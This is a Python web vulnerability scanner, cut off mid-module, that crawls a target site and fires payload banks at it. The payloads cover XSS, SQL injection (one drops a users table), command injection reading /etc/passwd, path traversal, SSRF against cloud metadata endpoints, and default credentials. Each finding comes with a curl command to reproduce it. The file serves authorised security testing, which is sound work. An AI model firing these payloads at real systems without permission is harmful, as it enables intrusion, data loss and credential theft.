#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
╔══════════════════════════════════════════════════════════════════════╗
║          OWASP Top 10 Deep Scanner  •  v3.0.0                        ║
║          by Kandeel  •  github.com/lambo7                            ║
╠══════════════════════════════════════════════════════════════════════╣
║  Deep crawler + behavior analysis + multi-step flow tracking         ║
║  JWT / IDOR / Auth logic / Parameter fuzzing / Response diffing      ║
║  Usage: python3 scanner.py -u https://target.com                     ║
╚══════════════════════════════════════════════════════════════════════╝
Legal: Only scan systems you own or have written permission to test.
"""

import argparse, base64, concurrent.futures, hashlib, html, json, os
import re, socket, ssl, sys, time, urllib.parse, warnings, threading
from collections import defaultdict, deque
from datetime import datetime
from difflib import SequenceMatcher
from typing import Dict, List, Optional, Set, Tuple

import requests, urllib3
from bs4 import BeautifulSoup
from colorama import Fore, Style, init

warnings.filterwarnings("ignore")
urllib3.disable_warnings()
init(autoreset=True)

VERSION = "3.0.0"

# ═══════════════════════════════════════════════════════════════════════
#  CONSTANTS & PAYLOAD BANKS
# ═══════════════════════════════════════════════════════════════════════

SEVERITY_COLORS = {
    "CRITICAL": Fore.RED + Style.BRIGHT,
    "HIGH":     Fore.MAGENTA + Style.BRIGHT,
    "MEDIUM":   Fore.YELLOW + Style.BRIGHT,
    "LOW":      Fore.CYAN,
    "INFO":     Fore.WHITE,
}
SEVERITY_ORDER = {"CRITICAL": 5, "HIGH": 4, "MEDIUM": 3, "LOW": 2, "INFO": 1}
CVSS_MAP = {"CRITICAL": "9.0-10.0", "HIGH": "7.0-8.9",
            "MEDIUM": "4.0-6.9",   "LOW": "0.1-3.9", "INFO": "0.0"}
OWASP_REFS = {
    "A01": "https://owasp.org/Top10/A01_2021-Broken_Access_Control/",
    "A02": "https://owasp.org/Top10/A02_2021-Cryptographic_Failures/",
    "A03": "https://owasp.org/Top10/A03_2021-Injection/",
    "A04": "https://owasp.org/Top10/A04_2021-Insecure_Design/",
    "A05": "https://owasp.org/Top10/A05_2021-Security_Misconfiguration/",
    "A06": "https://owasp.org/Top10/A06_2021-Vulnerable_and_Outdated_Components/",
    "A07": "https://owasp.org/Top10/A07_2021-Identification_and_Authentication_Failures/",
    "A08": "https://owasp.org/Top10/A08_2021-Software_and_Data_Integrity_Failures/",
    "A09": "https://owasp.org/Top10/A09_2021-Security_Logging_and_Monitoring_Failures/",
    "A10": "https://owasp.org/Top10/A10_2021-Server_Side_Request_Forgery/",
}
DEFAULT_UA = ("Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 "
              "(KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36")

# ── Payload banks ────────────────────────────────────────────────────
XSS_PAYLOADS = [
    '<script>alert(1)</script>',
    '"><script>alert(1)</script>',
    "'><script>alert(1)</script>",
    '<img src=x onerror=alert(1)>',
    '"><img src=x onerror=alert(1)>',
    '<svg/onload=alert(1)>',
    '"><svg onload=alert(1)>',
    '<body onload=alert(1)>',
    'javascript:alert(1)',
    '<iframe src="javascript:alert(1)">',
    '{{7*7}}',   # SSTI
    '${7*7}',
    '<ScRiPt>alert(1)</ScRiPt>',
    '%3Cscript%3Ealert(1)%3C%2Fscript%3E',
]

SQLI_PAYLOADS = [
    "'", "''", "\\", '`',
    "' OR '1'='1", "' OR 1=1--", "' OR 1=1#",
    "admin'--", "admin' OR '1'='1'--",
    "') OR ('1'='1",
    '" OR "1"="1',
    "' UNION SELECT NULL--",
    "' UNION SELECT NULL,NULL--",
    "' UNION SELECT NULL,NULL,NULL--",
    "' AND 1=1--", "' AND 1=2--",
    "' AND SLEEP(3)--",
    "'; WAITFOR DELAY '0:0:3'--",
    "' AND pg_sleep(3)--",
    "1 AND SLEEP(3)",
    "1; DROP TABLE users--",
    "' OR SLEEP(3)#",
]

SQLI_ERRORS = [
    r"SQL syntax.*?MySQL", r"Warning.*?mysqli?",
    r"MySQLSyntaxErrorException", r"PostgreSQL.*?ERROR",
    r"Warning.*?pg_", r"SQLite.*?error", r"SQLITE_ERROR",
    r"ORA-[0-9]{4}", r"Oracle error", r"Driver.*?SQL[\-_ ]*Server",
    r"ODBC SQL Server Driver", r"SQLErrorCode",
    r"com\.mysql\.jdbc", r"java\.sql\.SQLException",
    r"Hibernate.*?exception", r"org\.hibernate",
    r"PG::SyntaxError", r"check the manual that.*?MySQL",
    r"valid MySQL result", r"Npgsql\.",
]

CMDI_PAYLOADS = [
    "; id", "| id", "`id`", "$(id)",
    "; whoami", "| whoami", "&& id", "|| id",
    "; cat /etc/passwd", "| cat /etc/passwd",
    "; sleep 3", "| sleep 3", "`sleep 3`",
    "$(sleep 3)", "\n/usr/bin/id\n",
]

LFI_PAYLOADS = [
    "../../../etc/passwd",
    "../../../../etc/passwd",
    "../../../../../etc/passwd",
    "../../../../../../etc/passwd",
    "../" * 8 + "etc/passwd",
    "....//....//....//etc/passwd",
    "..%2F..%2F..%2Fetc%2Fpasswd",
    "..%252F..%252F..%252Fetc%252Fpasswd",
    "/etc/passwd",
    "file:///etc/passwd",
    "php://filter/read=convert.base64-encode/resource=index.php",
    "php://input",
    "/proc/self/environ",
    "C:\\Windows\\System32\\drivers\\etc\\hosts",
    "..\\..\\..\\Windows\\System32\\drivers\\etc\\hosts",
]

SSRF_PAYLOADS = [
    "http://127.0.0.1",
    "http://localhost",
    "http://0.0.0.0",
    "http://[::1]",
    "http://0177.0.0.1",
    "http://2130706433",
    "http://169.254.169.254/latest/meta-data/",
    "http://169.254.169.254/computeMetadata/v1/",
    "http://100.100.100.200/latest/meta-data/",
    "http://192.168.1.1",
    "http://10.0.0.1",
    "file:///etc/passwd",
    "dict://127.0.0.1:11211/stats",
    "gopher://127.0.0.1:6379/_PING",
    "http://127.0.0.1:8080",
    "http://127.0.0.1:443",
    "http://127.0.0.1:22",
]

ADMIN_PATHS = [
    "/admin", "/admin/", "/administrator", "/admin.php",
    "/admin/login", "/admin/login.php", "/admin/index.php",
    "/panel", "/dashboard", "/console", "/management",
    "/manage", "/webadmin", "/wp-admin", "/phpmyadmin",
    "/backend", "/control", "/controlpanel", "/adminpanel",
    "/superadmin", "/siteadmin", "/api/admin", "/api/v1/admin",
    "/user/admin", "/manager", "/admin/users", "/admin/config",
    "/private", "/secure", "/hidden", "/secret",
    "/forget", "/forgot", "/forgot-password", "/reset",
    "/reset-password", "/password/reset", "/account/forgot",
    "/auth/reset", "/users/password/new",
]

SENSITIVE_FILES = [
    "/.env", "/.env.local", "/.env.production", "/.env.backup",
    "/config.php", "/config.yml", "/config.yaml", "/config.json",
    "/configuration.php", "/settings.php", "/database.php",
    "/.git/config", "/.git/HEAD", "/.svn/entries",
    "/web.config", "/phpinfo.php", "/info.php", "/test.php",
    "/.htaccess", "/.htpasswd", "/robots.txt", "/sitemap.xml",
    "/server-status", "/backup.sql", "/database.sql",
    "/wp-config.php", "/composer.json", "/package.json",
    "/Dockerfile", "/docker-compose.yml",
    "/api/swagger.json", "/swagger.json", "/openapi.json",
    "/api-docs", "/.DS_Store", "/Makefile",
    "/secrets.json", "/credentials.json", "/credentials",
]

DEFAULT_CREDS = [
    ("admin", "admin"), ("admin", "password"), ("admin", "Password1"),
    ("admin", "123456"), ("admin", "admin123"), ("admin", "letmein"),
    ("administrator", "administrator"), ("administrator", "password"),
    ("root", "root"), ("root", "toor"), ("root", "password"),
    ("guest", "guest"), ("test", "test"), ("demo", "demo"),
    ("admin", ""), ("user", "user"), ("tomcat", "tomcat"),
    ("tomcat", "s3cret"), ("admin", "qwerty"), ("admin", "admin@123"),
]

SEC_HEADERS = {
    "Strict-Transport-Security": "Missing HSTS — allows protocol downgrade",
    "Content-Security-Policy":   "Missing CSP — XSS not mitigated at header level",
    "X-Frame-Options":           "Missing X-Frame-Options — clickjacking risk",
    "X-Content-Type-Options":    "Missing MIME-sniffing protection",
    "Referrer-Policy":           "Missing referrer policy",
    "Permissions-Policy":        "Missing permissions policy",
    "X-XSS-Protection":          "Missing legacy XSS header",
    "Cache-Control":             "Missing cache-control header",
}

SSRF_PARAM_NAMES = [
    "url", "uri", "link", "src", "source", "target", "redirect",
    "next", "dest", "destination", "redir", "page", "feed", "host",
    "endpoint", "callback", "continue", "return", "returnUrl",
    "goto", "fetch", "proxy", "remote", "image", "img", "load",
    "resource", "path", "file", "doc", "data", "api",
]

ID_PARAM_NAMES = [
    "id", "user_id", "uid", "account", "account_id", "profile",
    "profile_id", "doc", "document_id", "order", "order_id",
    "invoice", "invoice_id", "file_id", "item", "item_id",
    "record", "record_id", "customer", "customer_id",
]

# ═══════════════════════════════════════════════════════════════════════
#  FINDING
# ═══════════════════════════════════════════════════════════════════════

class Finding:
    _counter = 0
    _lock = threading.Lock()

    def __init__(self, owasp_code, category, severity, title,
                 description, evidence="", url="", parameter="",
                 payload="", remediation="", cwe="",
                 curl_cmd="", steps=""):
        with Finding._lock:
            Finding._counter += 1
            self.id = Finding._counter
        self.owasp_code  = owasp_code
        self.category    = category
        self.severity    = severity.upper()
        self.title       = title
        self.description = description
        self.evidence    = evidence
        self.url         = url
        self.parameter   = parameter
        self.payload     = payload
        self.remediation = remediation
        self.cwe         = cwe
        self.curl_cmd    = curl_cmd   # ready-to-run curl reproduction
        self.steps       = steps      # step-by-step exploit
        self.timestamp   = datetime.now().strftime("%H:%M:%S")
        self.cvss_range  = CVSS_MAP.get(self.severity, "N/A")

    def to_dict(self):
        return {k: v for k, v in self.__dict__.items()
                if not k.startswith("_")}


# ═══════════════════════════════════════════════════════════════════════
#  PRINTER
# ═══════════════════════════════════════════════════════════════════════

class P:
    _lock = threading.Lock()

    @staticmethod
    def banner(target, threads):
        print(f"""
{Fore.CYAN + Style.BRIGHT}
 ██████╗ ██╗    ██╗ █████╗ ███████╗██████╗       ███████╗ ██████╗ █████╗ ███╗   ██╗
██╔═══██╗██║    ██║██╔══██╗██╔════╝██╔══██╗      ██╔════╝██╔════╝██╔══██╗████╗  ██║
██║   ██║██║ █╗ ██║███████║███████╗██████╔╝      ███████╗██║     ███████║██╔██╗ ██║
██║   ██║██║███╗██║██╔══██║╚════██║██╔═══╝       ╚════██║██║     ██╔══██║██║╚██╗██║
╚██████╔╝╚███╔███╔╝██║  ██║███████║██║           ███████║╚██████╗██║  ██║██║ ╚████║
 ╚═════╝  ╚══╝╚══╝ ╚═╝  ╚═╝╚══════╝╚═╝           ╚══════╝ ╚═════╝╚═╝  ╚═╝╚═╝  ╚═══╝
{Style.RESET_ALL}
{Fore.WHITE}  OWASP Top 10 Deep Scanner  •  v{VERSION}  •  Deep Crawl + Behavior Analysis
{Fore.YELLOW}  Author: Kandeel  •  github.com/lambo7  •  Educational Use Only
{Style.RESET_ALL}
{Fore.WHITE + Style.BRIGHT}{'─'*72}{Style.RESET_ALL}
  {Fore.CYAN}Target  :{Style.RESET_ALL} {target}
  {Fore.CYAN}Threads :{Style.RESET_ALL} {threads}
  {Fore.CYAN}Started :{Style.RESET_ALL} {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}
{Fore.WHITE + Style.BRIGHT}{'─'*72}{Style.RESET_ALL}
""")

    @staticmethod
    def section(code, name):
        with P._lock:
            print(f"\n{Fore.BLUE + Style.BRIGHT}╔{'═'*70}╗")
            print(f"║  [{code}] {name:<64}║")
            print(f"╚{'═'*70}╝{Style.RESET_ALL}")

    @staticmethod
    def finding(f: Finding):
        col = SEVERITY_COLORS.get(f.severity, Fore.WHITE)
        with P._lock:
            print(f"  {col}[{f.severity:^8}]{Style.RESET_ALL}  {f.title}")
            if f.url:
                print(f"           {Fore.WHITE}URL      : {f.url}{Style.RESET_ALL}")
            if f.parameter:
                print(f"           {Fore.WHITE}Param    : {f.parameter}{Style.RESET_ALL}")
            if f.payload:
                pl = f.payload[:90] + "…" if len(f.payload) > 90 else f.payload
                print(f"           {Fore.GREEN}Payload  : {pl}{Style.RESET_ALL}")
            if f.evidence:
                ev = f.evidence[:130] + "…" if len(f.evidence) > 130 else f.evidence
                print(f"           {Fore.YELLOW}Evidence : {ev}{Style.RESET_ALL}")
            if f.curl_cmd:
                print(f"           {Fore.CYAN}cURL     : {f.curl_cmd[:120]}{Style.RESET_ALL}")

    @staticmethod
    def info(msg):
        with P._lock:
            print(f"  {Fore.CYAN}[*]{Style.RESET_ALL} {msg}")

    @staticmethod
    def ok(msg):
        with P._lock:
            print(f"  {Fore.GREEN}[+]{Style.RESET_ALL} {msg}")

    @staticmethod
    def warn(msg):
        with P._lock:
            print(f"  {Fore.YELLOW}[!]{Style.RESET_ALL} {msg}")

    @staticmethod
    def err(msg):
        with P._lock:
            print(f"  {Fore.RED}[-]{Style.RESET_ALL} {msg}")

    @staticmethod
    def crawl(msg):
        with P._lock:
            print(f"  {Fore.BLUE}[~]{Style.RESET_ALL} {msg}")


# ═══════════════════════════════════════════════════════════════════════
#  HTTP CLIENT
# ═══════════════════════════════════════════════════════════════════════

class HTTP:
    def __init__(self, cookies=None, timeout=10, proxy=None):
        self.timeout = timeout
        self.s = requests.Session()
        self.s.verify = False
        self.s.headers.update({"User-Agent": DEFAULT_UA,
                                "Accept": "text/html,application/xhtml+xml,*/*;q=0.9",
                                "Accept-Language": "en-US,en;q=0.5"})
        if cookies:
            self.s.cookies.update(cookies)
        if proxy:
            self.s.proxies = {"http": proxy, "https": proxy}

    def get(self, url, params=None, headers=None, allow_redirects=True, timeout=None):
        try:
            return self.s.get(url, params=params, headers=headers,
                               timeout=timeout or self.timeout,
                               allow_redirects=allow_redirects)
        except Exception:
            return None

    def post(self, url, data=None, json=None, headers=None, allow_redirects=True, timeout=None):
        try:
            return self.s.post(url, data=data, json=json, headers=headers,
                                timeout=timeout or self.timeout,
                                allow_redirects=allow_redirects)
        except Exception:
            return None

    def request(self, method, url, **kwargs):
        try:
            return self.s.request(method, url,
                                   timeout=kwargs.pop("timeout", self.timeout),
                                   verify=False, **kwargs)
        except Exception:
            return None

    def timed_get(self, url, params=None):
        t = time.time()
        r = self.get(url, params=params, timeout=self.timeout + 5)
        return r, time.time() - t

    def timed_post(self, url, data=None):
        t = time.time()
        r = self.post(url, data=data, timeout=self.timeout + 5)
        return r, time.time() - t


# ═══════════════════════════════════════════════════════════════════════
#  ENDPOINT DATA CLASS
# ═══════════════════════════════════════════════════════════════════════

class Endpoint:
    """Represents one discovered endpoint with all context."""
    def __init__(self, url, method="GET", params=None,
                 form_data=None, ep_type="link",
                 referer="", content_type=""):
        self.url          = url
        self.method       = method.upper()
        self.params       = params or {}       # GET params
        self.form_data    = form_data or {}    # POST body
        self.ep_type      = ep_type            # link/form/api/js
        self.referer      = referer
        self.content_type = content_type

    def __repr__(self):
        return f"<Endpoint {self.method} {self.url}>"


# ═══════════════════════════════════════════════════════════════════════
#  DEEP CRAWLER
# ═══════════════════════════════════════════════════════════════════════

class DeepCrawler:
    """
    BFS crawler that discovers:
    - All <a href> links
    - All <form> elements (action + inputs)
    - JavaScript API endpoints (fetch/axios/XMLHttpRequest patterns)
    - Sitemap.xml and robots.txt paths
    - Hidden inputs (including CSRF tokens)
    """

    JS_URL_PATTERNS = [
        r"""(?:fetch|axios\.(?:get|post|put|delete|patch)|XMLHttpRequest)\s*\(\s*['"`]([^'"`\s]+)['"`]""",
        r"""(?:url|endpoint|api_url|apiUrl|baseUrl|base_url)\s*[:=]\s*['"`]([^'"`\s]{3,100})['"`]""",
        r"""['"`]((?:/api/|/v\d/|/rest/)[^'"`\s]{2,80})['"`]""",
    ]

    def __init__(self, http: HTTP, base_url: str, max_pages=80, threads=10):
        self.http      = http
        self.base      = base_url.rstrip("/")
        self.origin    = urllib.parse.urlparse(self.base).netloc
        self.max_pages = max_pages
        self.threads   = threads
        self.visited:  Set[str] = set()
        self.queue:    deque    = deque([base_url])
        self.endpoints: List[Endpoint] = []
        self.pages:     Dict[str, str] = {}   # url → body text
        self._lock      = threading.Lock()

    def crawl(self):
        P.info("Starting deep crawler …")
        self._seed_robots()
        self._seed_sitemap()

        while self.queue and len(self.visited) < self.max_pages:
            batch = []
            while self.queue and len(batch) < self.threads:
                url = self.queue.popleft()
                if url not in self.visited:
                    batch.append(url)
                    self.visited.add(url)
            if not batch:
                break
            with concurrent.futures.ThreadPoolExecutor(max_workers=self.threads) as pool:
                list(pool.map(self._process_page, batch))

        P.ok(f"Crawl complete — {len(self.visited)} pages, "
             f"{len(self.endpoints)} endpoints discovered")
        return self.endpoints

    def _process_page(self, url):
        resp = self.http.get(url, timeout=8)
        if not resp:
            return
        ct = resp.headers.get("Content-Type", "")
        if "javascript" in ct:
            self._parse_js(resp.text, url)
            return
        if "html" not in ct and "text" not in ct:
            return
        with self._lock:
            self.pages[url] = resp.text

        soup = BeautifulSoup(resp.text, "html.parser")
        self._extract_links(soup, url)
        self._extract_forms(soup, url)
        self._extract_js_urls(soup, url)

    def _extract_links(self, soup, base_url):
        for tag in soup.find_all(["a", "area", "link"], href=True):
            href = tag["href"].strip()
            if href.startswith(("mailto:", "tel:", "javascript:", "#")):
                continue
            full = urllib.parse.urljoin(base_url, href)
            full = full.split("#")[0]
            parsed = urllib.parse.urlparse(full)
            if parsed.netloc != self.origin:
                continue

            # Record as endpoint with params
            qs = urllib.parse.parse_qs(parsed.query)
            params = {k: v[0] for k, v in qs.items()}
            ep = Endpoint(full, "GET", params=params,
                          ep_type="link", referer=base_url)
            with self._lock:
                self.endpoints.append(ep)
                if full not in self.visited:
                    self.queue.append(full)

    def _extract_forms(self, soup, base_url):
        for form in soup.find_all("form"):
            action  = form.get("action", "")
            method  = form.get("method", "GET").upper()
            enc     = form.get("enctype", "")
            form_url = urllib.parse.urljoin(base_url, action) if action else base_url

            # Collect all inputs preserving CSRF tokens exactly
            data = {}
            for inp in form.find_all(["input", "textarea", "select", "button"]):
                name = inp.get("name", "")
                if not name:
                    continue
                val = inp.get("value", "")
                # Preserve hidden field values (CSRF tokens etc.)
                if inp.get("type", "").lower() == "hidden":
                    data[name] = val
                else:
                    data[name] = val or "test"

            ep = Endpoint(form_url, method, form_data=data,
                          ep_type="form", referer=base_url,
                          content_type=enc)
            with self._lock:
                self.endpoints.append(ep)

        # Find password-reset / forgot patterns even if not linked
        text = soup.get_text().lower()
        for keyword in ["forgot", "reset", "forget", "recover"]:
            if keyword in text:
                # Try to infer path
                for guess in [f"/{keyword}", f"/{keyword}-password",
                               f"/password/{keyword}"]:
                    full = self.base + guess
                    with self._lock:
                        if full not in self.visited:
                            self.queue.append(full)

    def _extract_js_urls(self, soup, base_url):
        for script in soup.find_all("script"):
            src = script.get("src")
            if src:
                js_url = urllib.parse.urljoin(base_url, src)
                if urllib.parse.urlparse(js_url).netloc == self.origin:
                    with self._lock:
                        if js_url not in self.visited:
                            self.queue.append(js_url)
            else:
                if script.string:
                    self._parse_js(script.string, base_url)

    def _parse_js(self, js_text, base_url):
        for pattern in self.JS_URL_PATTERNS:
            for match in re.finditer(pattern, js_text, re.IGNORECASE):
                path = match.group(1)
                if path.startswith(("http://", "https://")):
                    parsed = urllib.parse.urlparse(path)
                    if parsed.netloc != self.origin:
                        continue
                    full = path
                else:
                    full = urllib.parse.urljoin(self.base, path)
                parsed = urllib.parse.urlparse(full)
                if parsed.netloc != self.origin:
                    continue
                ep = Endpoint(full, "GET", ep_type="js", referer=base_url)
                with self._lock:
                    self.endpoints.append(ep)
                    if full not in self.visited:
                        self.queue.append(full)

    def _seed_robots(self):
        resp = self.http.get(self.base + "/robots.txt", timeout=5)
        if not resp or resp.status_code != 200:
            return
        for line in resp.text.splitlines():
            if line.lower().startswith(("disallow:", "allow:")):
                path = line.split(":", 1)[1].strip()
                if path and path != "/":
                    full = self.base + path
                    with self._lock:
                        if full not in self.visited:
                            self.queue.append(full)

    def _seed_sitemap(self):
        resp = self.http.get(self.base + "/sitemap.xml", timeout=5)
        if not resp or resp.status_code != 200:
            return
        for m in re.finditer(r'<loc>(.*?)</loc>', resp.text):
            url = m.group(1).strip()
            if urllib.parse.urlparse(url).netloc == self.origin:
                with self._lock:
                    if url not in self.visited:
                        self.queue.append(url)


# ═══════════════════════════════════════════════════════════════════════
#  RESPONSE DIFFER  (behavior analysis engine)
# ═══════════════════════════════════════════════════════════════════════

class Differ:
    """Compares baseline vs injected response to detect behavioral differences."""

    @staticmethod
    def similarity(a: str, b: str) -> float:
        return SequenceMatcher(None, a[:3000], b[:3000]).ratio()

    @staticmethod
    def significant(base_resp, test_resp, threshold=0.15) -> bool:
        if base_resp is None or test_resp is None:
            return False
        if base_resp.status_code != test_resp.status_code:
            return True
        size_diff = abs(len(base_resp.text) - len(test_resp.text))
        if size_diff > 200:
            return True
        sim = Differ.similarity(base_resp.text, test_resp.text)
        return sim < (1 - threshold)

    @staticmethod
    def keyword_appears(resp, keywords: list) -> str:
        """Return the first matching keyword found in response."""
        if not resp:
            return ""
        for kw in keywords:
            if kw.lower() in resp.text.lower():
                return kw
        return ""

    @staticmethod
    def payload_reflected_raw(resp, payload: str) -> bool:
        """Check if payload appears unencoded in response."""
        if not resp:
            return False
        return payload in resp.text

    @staticmethod
    def get_redirect_url(resp) -> str:
        if resp and resp.history:
            return resp.url
        return ""


# ═══════════════════════════════════════════════════════════════════════
#  BASE MODULE
# ═══════════════════════════════════════════════════════════════════════

class BaseModule:
    def __init__(self, http: HTTP, target: str, findings: list,
                 endpoints: List[Endpoint], pages: Dict[str, str]):
        self.http      = http
        self.target    = target.rstrip("/")
        self.findings  = findings
        self.endpoints = endpoints
        self.pages     = pages
        self._lock     = threading.Lock()

    def add(self, **kwargs) -> Finding:
        f = Finding(**kwargs)
        with self._lock:
            self.findings.append(f)
        P.finding(f)
        return f

    def url(self, path): return self.target + path

    def base_resp(self, url=None):
        return self.http.get(url or self.target)

    def forms(self):
        return [ep for ep in self.endpoints if ep.ep_type == "form"]

    def links(self):
        return [ep for ep in self.endpoints if ep.ep_type in ("link", "js")]

    def _do(self, ep: Endpoint, override_param=None, override_val=None):
        data = dict(ep.form_data)
        params = dict(ep.params)
        if override_param:
            if ep.method == "POST":
                data[override_param] = override_val
            else:
                params[override_param] = override_val
        if ep.method == "POST":
            return self.http.post(ep.url, data=data)
        return self.http.get(ep.url, params=params)

    def run(self): raise NotImplementedError


# ═══════════════════════════════════════════════════════════════════════
#  A01 — BROKEN ACCESS CONTROL
# ═══════════════════════════════════════════════════════════════════════

class A01(BaseModule):
    def run(self):
        P.section("A01", "Broken Access Control")
        with concurrent.futures.ThreadPoolExecutor(max_workers=15) as pool:
            pool.submit(self._admin_paths)
            pool.submit(self._idor)
            pool.submit(self._path_traversal)
            pool.submit(self._method_bypass)
            pool.submit(self._param_tampering)
        # Wait for all to finish (submit + shutdown)

    def _admin_paths(self):
        P.info("Probing admin/sensitive paths …")
        with concurrent.futures.ThreadPoolExecutor(max_workers=20) as pool:
            future_map = {pool.submit(self.http.get, self.url(p), None,
                                       None, False, 6): p
                          for p in ADMIN_PATHS}
            for future in concurrent.futures.as_completed(future_map):
                path = future_map[future]
                resp = future.result()
                if not resp:
                    continue
                if resp.status_code == 200 and len(resp.text) > 150:
                    # Distinguish reset pages from actual panels
                    is_reset = any(kw in path for kw in
                                   ["forget", "forgot", "reset", "recover"])
                    sev = "MEDIUM" if is_reset else "HIGH"
                    title = (f"Password Reset Endpoint Found: {path}"
                             if is_reset else f"Admin Panel Accessible: {path}")
                    self.add(
                        owasp_code="A01", category="Broken Access Control",
                        severity=sev, cwe="CWE-285",
                        title=title,
                        description=f"Path {path} returned HTTP 200.",
                        url=self.url(path),
                        evidence=f"HTTP 200 — {len(resp.text)} bytes",
                        remediation="Restrict access via authentication or IP allowlist.",
                        curl_cmd=f"curl -i {self.url(path)}",
                        steps=f"1. Visit {self.url(path)}\n2. Check for admin functionality or sensitive data.",
                    )
                elif resp.status_code == 403:
                    self.add(
                        owasp_code="A01", category="Broken Access Control",
                        severity="LOW", cwe="CWE-284",
                        title=f"Hidden Path Detected (403): {path}",
                        description="Path exists but returns 403 — may be bypassable.",
                        url=self.url(path),
                        remediation="Verify 403 cannot be bypassed via header tricks.",
                        curl_cmd=f"curl -i -H 'X-Original-URL: {path}' {self.target}/",
                    )

    def _idor(self):
        P.info("Testing IDOR on discovered parameters …")
        id_re = re.compile(
            r'[?&](' + '|'.join(ID_PARAM_NAMES) + r')=(\d+)', re.I)

        tested = set()
        for ep in self.endpoints[:40]:
            m = id_re.search(ep.url)
            if not m:
                continue
            param, orig_id = m.group(1), m.group(2)
            key = (ep.url.split("?")[0], param)
            if key in tested:
                continue
            tested.add(key)

            base_r = self.http.get(ep.url)
            if not base_r or base_r.status_code != 200:
                continue

            for test_id in ["1", "2", "0", str(int(orig_id) + 1),
                             str(int(orig_id) - 1), "9999", "100"]:
                if test_id == orig_id:
                    continue
                test_url = re.sub(
                    rf'([?&]{param}=)\d+', rf'\g<1>{test_id}', ep.url)
                test_r = self.http.get(test_url)
                if (test_r and test_r.status_code == 200
                        and Differ.significant(base_r, test_r, threshold=0.1)):
                    self.add(
                        owasp_code="A01", category="Broken Access Control",
                        severity="HIGH", cwe="CWE-639",
                        title=f"IDOR — Parameter '{param}'",
                        description=f"Accessing ID={test_id} returns different data than ID={orig_id}.",
                        url=test_url, parameter=param,
                        evidence=f"ID {orig_id} → {len(base_r.text)}B, ID {test_id} → {len(test_r.text)}B",
                        remediation="Enforce object-level authorization. Verify ownership on every request.",
                        curl_cmd=f"curl -b 'session=YOUR_COOKIE' '{test_url}'",
                        steps=(f"1. Login as User A\n2. Note your ID in URL: {param}={orig_id}\n"
                               f"3. Change to {param}={test_id}\n4. If you see different user's data → IDOR confirmed"),
                    )
                    break

    def _path_traversal(self):
        P.info("Testing path traversal / LFI …")
        file_params = ["file", "path", "doc", "page", "load", "read",
                       "include", "template", "name", "img", "image"]
        lfi_indicators = ["root:", "/bin/", "daemon:", "nobody:",
                          "[boot", "WINDOWS\\system32", "uid="]

        # From discovered endpoints
        for ep in self.endpoints[:30]:
            all_params = list(ep.params.keys()) + list(ep.form_data.keys())
            for p in all_params:
                if p.lower() not in file_params:
                    continue
                for payload in LFI_PAYLOADS[:8]:
                    resp = self._do(ep, p, payload)
                    if resp:
                        kw = Differ.keyword_appears(resp, lfi_indicators)
                        if kw:
                            self.add(
                                owasp_code="A01", category="Broken Access Control",
                                severity="CRITICAL", cwe="CWE-22",
                                title="Path Traversal / LFI",
                                description=f"Parameter '{p}' reads files outside webroot.",
                                url=ep.url, parameter=p, payload=payload,
                                evidence=resp.text[:300],
                                remediation="Validate file paths with allowlist. Never pass user input directly to filesystem.",
                                curl_cmd=f"curl '{ep.url}?{p}={urllib.parse.quote(payload)}'",
                                steps=(f"1. Find parameter '{p}' at {ep.url}\n"
                                       f"2. Set value to: {payload}\n3. Read /etc/passwd from response"),
                            )
                            return

        # Direct probe on common params
        for param in file_params[:5]:
            for payload in LFI_PAYLOADS[:6]:
                resp = self.http.get(self.target, params={param: payload})
                if resp:
                    kw = Differ.keyword_appears(resp, lfi_indicators)
                    if kw:
                        self.add(
                            owasp_code="A01", category="Broken Access Control",
                            severity="CRITICAL", cwe="CWE-22",
                            title="Path Traversal / LFI (Direct)",
                            description=f"Root URL parameter '{param}' enables file read.",
                            url=self.target, parameter=param, payload=payload,
                            evidence=resp.text[:300],
                            remediation="Sanitize and validate file path inputs.",
                            curl_cmd=f"curl '{self.target}?{param}={urllib.parse.quote(payload)}'",
                        )
                        return

    def _method_bypass(self):
        P.info("Testing HTTP method override bypass …")
        override_headers = [
            "X-HTTP-Method-Override", "X-Method-Override",
            "X-Original-URL", "X-Rewrite-URL", "X-Custom-IP-Authorization",
        ]
        for path in ["/admin", "/dashboard", "/panel"]:
            url = self.url(path)
            for hdr in override_headers:
                resp = self.http.request("POST", url,
                                          headers={hdr: "GET"}, timeout=6)
                if resp and resp.status_code == 200 and len(resp.text) > 200:
                    self.add(
                        owasp_code="A01", category="Broken Access Control",
                        severity="HIGH", cwe="CWE-284",
                        title=f"HTTP Method Override Bypass ({hdr})",
                        description=f"Admin path {path} accessible via {hdr} header.",
                        url=url, parameter=hdr,
                        remediation="Ignore method override headers in production.",
                        curl_cmd=f"curl -X POST -H '{hdr}: GET' {url}",
                    )
                    break

    def _param_tampering(self):
        P.info("Testing privilege parameter tampering …")
        priv = {"admin": ["true", "1"], "role": ["admin", "superuser"],
                 "debug": ["true", "1"], "isAdmin": ["true", "1"],
                 "privilege": ["99", "admin"]}
        for param, vals in priv.items():
            for val in vals:
                resp = self.http.get(self.target, params={param: val})
                if resp and resp.status_code == 200:
                    kw = Differ.keyword_appears(
                        resp, ["admin panel", "manage users", "delete user", "admin dashboard"])
                    if kw:
                        self.add(
                            owasp_code="A01", category="Broken Access Control",
                            severity="HIGH", cwe="CWE-284",
                            title=f"Privilege Escalation via Parameter: {param}={val}",
                            description="Admin UI revealed by setting a privileged parameter.",
                            url=self.target, parameter=f"{param}={val}",
                            evidence=kw,
                            remediation="Never trust client-supplied privilege parameters.",
                            curl_cmd=f"curl '{self.target}?{param}={val}'",
                        )


# ═══════════════════════════════════════════════════════════════════════
#  A02 — CRYPTOGRAPHIC FAILURES
# ═══════════════════════════════════════════════════════════════════════

class A02(BaseModule):
    def run(self):
        P.section("A02", "Cryptographic Failures")
        self._protocol()
        self._tls()
        self._sensitive_exposure()
        self._cookie_flags()

    def _protocol(self):
        P.info("Checking protocol security …")
        p = urllib.parse.urlparse(self.target)
        if p.scheme == "http":
            self.add(
                owasp_code="A02", category="Cryptographic Failures",
                severity="HIGH", cwe="CWE-319",
                title="Plaintext HTTP (No TLS)",
                description="All data transmitted unencrypted.",
                url=self.target,
                remediation="Enforce HTTPS site-wide. Add HSTS header.",
                curl_cmd=f"curl -I {self.target}",
            )
        else:
            http_url = self.target.replace("https://", "http://", 1)
            r = self.http.get(http_url, allow_redirects=False, timeout=5)
